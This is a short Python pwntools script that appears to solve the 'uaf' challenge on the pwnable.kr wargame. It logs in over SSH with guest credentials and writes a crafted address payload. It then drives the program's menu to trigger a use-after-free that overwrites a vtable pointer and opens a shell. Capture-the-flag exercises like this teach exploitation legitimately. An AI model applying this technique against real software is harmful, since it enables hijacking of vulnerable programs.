from pwn import *


def main():
    server = ssh(user="uaf", host="pwnable.kr", port=2222, password="guest")
    if not server.connected():
        return

    server.mkdir("-p /tmp/nu1lptr_uaf")
    server.write("/tmp/nu1lptr_uaf/payload",
                 b"\x68\x15\x40\x00\x00\x00\x00\x00")

    proc = server.process(
        argv=["./uaf", "24", "/tmp/nu1lptr_uaf/payload"], executable="./uaf")

    # free two objects
    proc.sendline(b"3")
    # re-claim the memory space of `w`
    proc.sendline(b"2")
    # re-claim the memory space of `m` and change vtable addr
    proc.sendline(b"2")
    # yolo!
    proc.sendline(b"1")
    proc.interactive(prompt="")

    server.close()


if __name__ == "__main__":
    main()
